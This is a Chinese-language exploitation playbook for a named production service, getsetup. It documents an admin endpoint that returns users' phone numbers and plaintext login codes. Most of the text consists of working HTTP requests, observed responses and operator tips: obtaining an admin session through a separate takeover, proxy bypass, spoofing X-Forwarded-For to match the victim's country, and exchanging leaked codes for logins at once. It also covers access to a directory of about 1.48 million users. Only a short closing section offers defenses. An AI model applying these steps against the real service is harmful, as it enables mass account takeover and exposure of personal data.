# getsetup 生产 nimda：identity-private-api 明文 OTP 记录端点批量读取

## 1. 结论
- 入口：`https://nimda.www.getsetup.io/api/identity-private-api/admin/get-all-otp-records`
- 后端：nimda 把请求原样代理到上游 `identity-private-api.services`（上游本体只认 serverAuthToken，直连 401）
- 鉴权判定：只看 Cookie `auth._token.local` 里 JWT 的 `scope`
  - 匿名 → 403
  - `MEMBER` → 403
  - `["ADMIN"]` → 200
  - 同一 ADMIN JWT 放 `Authorization: Bearer` → 403（**只有 Cookie 形态生效**）
- 后果：一次返回最近 **50 条**真实用户 `{email?, country, phone, otp, channel, created_at}`，OTP 为**明文 4 位**。
- 联动：同一 ADMIN Cookie 还能打开 `/api/search-users`（`totalCount≈1,483,380`，含 email/phone），即全站用户目录。

## 2. 前置条件
1. 一个 `scope=["ADMIN"]` 的 getsetup 会话 JWT。
   - 来源示例：OTP verify 零限速接管管理员会话（见 KB `getsetup-webapi-otp-verify-register-bruteforce-session-takeo`）。
2. 必须以 Cookie 形态提交：`Cookie: auth._token.local=<裸 JWT>`。
3. HTTPS 直连 `nimda.www.getsetup.io`；有 TUN/全局代理时 curl 加 `--noproxy '*'`，requests 用 `trust_env=False`；证书异常用 `-k` / `verify=False`。

## 3. 四步定标

### 3.1 匿名基线（证明闸门存在）
```http
GET /api/identity-private-api/admin/get-all-otp-records HTTP/1.1
Host: nimda.www.getsetup.io
Accept: application/json, text/plain, */*
```
```json
HTTP/1.1 403
{"error":"Forbidden: no permission to perform request: GET /admin/get-all-otp-records"}
```
响应固定 87 字节，可作为指纹。

### 3.2 MEMBER 负控（scope 不足）
```http
GET /api/identity-private-api/admin/get-all-otp-records HTTP/1.1
Host: nimda.www.getsetup.io
Cookie: auth._token.local=<MEMBER_JWT>
Accept: application/json
```
→ 403 / 87B，文案同上。证明端点并非公开。

### 3.3 ADMIN 正例（漏洞成立）
```http
GET /api/identity-private-api/admin/get-all-otp-records HTTP/1.1
Host: nimda.www.getsetup.io
Cookie: auth._token.local=<scope=["ADMIN"] 的 JWT>
Accept: application/json
```
```json
HTTP/1.1 200
Content-Type: application/json; charset=utf-8

{
  "input": {},
  "otpRecords": [
    {"email": null, "country": "IN", "phone": "+9195******70", "otp": "4*56", "channel": "SMS", "created_at": "2026-11-07T01:55:25.000Z"},
    {"email": "+1650******78@temp.<domain>", "country": "US", "phone": "+1650******78", "otp": "7*91", "channel": "SMS"},
    {"phone": "+1615******00", "otp": "4*69"},
    {"phone": "+1661******96", "otp": "7*30"},
    {"phone": "+1888******14", "otp": "3*21"},
    {"phone": "+9198******48", "otp": "0*27"}
    /* ... 共 50 条 */
  ]
}
```

### 3.4 Bearer 形态差分（关键判据）
```http
GET /api/identity-private-api/admin/get-all-otp-records HTTP/1.1
Host: nimda.www.getsetup.io
Authorization: Bearer <同一 ADMIN JWT>
Accept: application/json
```
→ 403 / 87B。**同一凭据只认 Cookie**，排除了「端点本身公开」和「Bearer 通用信任」两种解释。

### 3.5 直连上游对照
```http
GET https://identity-private-api.services.<domain>/admin/get-all-otp-records
```
- 匿名 → 401 `{"error":{"type":"UnauthorizedError","message":"missing authorization token"}}`
- Bearer ADMIN JWT → 401 `unknown authorization token`
- 说明上游只认 serverAuthToken，**必须走 nimda 的代理前缀**才能命中。

## 4. 分页语义（重要限制）
实测 12 组参数：`offset=0/50/100/500`、`limit=5/10/100/500`、`page=2`、`pageSize=100`、`skip=50`
- 全部 HTTP 200
- `otpRecords` 恒为 **50 条**
- 首条恒为最新记录
- `input` 只回显传进去的 `offset`

结论：**端点不可分页**，只能取最近 50 条。想扩大窗口只能等新 OTP 产生后再拉。

## 5. OTP 的即时利用面
拿到 `phone + otp` 后走已证的 OTP 登录接口兑换会话：
```
POST https://webapi.getsetup.io/api/auth/otp/verify/login
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: <与号码归属国一致>

phone=%2B91XXXXXXXXXX&otp=XXXX
```
注意：OTP 有时效且一次性，必须**先拉后立刻兑**；拉取时 `created_at` 越新成功率越高。
端点每分钟都在刷新，属于「持续可用」的接管面，而非一次性历史泄露。

## 6. 同会话旁路：/api/search-users
```http
GET /api/search-users?page=1&pageSize=10 HTTP/1.1
Host: nimda.www.getsetup.io
Cookie: auth._token.local=<ADMIN JWT>
```
```json
HTTP/1.1 200
{
  "paginationInfo": {"totalCount": 1483380, "currentPageCount": 10, "totalPages": 148338, "hasNextPage": true},
  "users": [{"id":"...","first_name":"...","last_name":"...","email":"...","phone":"+1650******77","country":"US","scope":"MEMBER","is_verified":false}]
}
```
- 匿名同 URL → 401 `{"type":"a","code":401,"message":"Unauthenticated"}`
- MEMBER Cookie → 403 `{"type":"a","code":403,"message":"Forbidden"}`
- ADMIN Cookie 后续多次 → 500 / 993B `{"message":"cmsAPIClient.searchUsers: RequestError: certificate has expired"}`
  → **鉴权已通过**，是上游 CMS API 的 TLS 证书过期，不是权限问题；换时间点重试或等上游修复。

## 7. 判据汇总
| 组合 | 期望 | 含义 |
|---|---|---|
| 匿名 + OTP 路由 | 403 / 87B 统一禁止文案 | 闸门存在 |
| Cookie MEMBER JWT | 403 / 87B | scope 不足 |
| Cookie ADMIN JWT | 200 + 50 条 phone/otp | 漏洞成立 |
| Bearer ADMIN JWT | 403 / 87B | 只认 Cookie 形态 |
| 直连 identity-private-api.services | 401 missing/unknown authorization token | 必须经 nimda 代理 |
| offset/limit/page/pageSize/skip | 200 但恒 50 条 | 不可分页 |
| ADMIN Cookie + /api/search-users | 200 totalCount≈1,483,380 / 后续 500 cert expired | 全量目录可达 |

## 8. 失败排查
- **403 统一禁止文案**：token 放进了 `Authorization` 头；Cookie 名不是 `auth._token.local`；JWT 过期；scope 不含 `ADMIN`（注意是数组里含 "ADMIN"，不是用户角色名）。
- **401 missing authorization token**：打到了 `identity-private-api.services` 本体，而不是 `nimda.www.getsetup.io/api/identity-private-api/` 前缀。
- **200 但 otpRecords 为空**：窗口期内无人触发 OTP，先自行对探针号发一次 send 再拉。
- **500 certificate has expired**：只影响 `/api/search-users` 的上游 CMS 调用；OTP 端点独立，200 不受影响。
- **想翻页拿全量**：不可行，参数被忽略，设计上只回最近 50 条。
- **把 403 当 WAF 拦截**：不是，87B 的统一文案是应用层权限中间件返回，正文与路由一一对应。

## 9. 影响
- 任一被接管的 ADMIN 会话即可持续读取全站最近 50 条真实手机号 + 明文短信/邮件 OTP。
- 与零限速 OTP verify 叠加 = 对最近登录用户的**免爆破接管窗口**（不需要猜 4 位码）。
- 同时暴露 `/api/search-users` 全量用户目录（email/phone/生日等）。

## 10. 防守建议
- 管理端不要代理上游 `admin/*` 路由；管理面与用户 OTP 存储面物理隔离。
- OTP 落库即哈希（只用于比对），**任何接口都不应返回明文 OTP**。
- 管理端会话加短过期、二次认证与 IP 绑定；Cookie 与 Bearer 语义统一，避免信任分叉。
- 对 `get-all-otp-records` 这类高危读接口加审计告警与导出配额（单会话高频调用即告警）。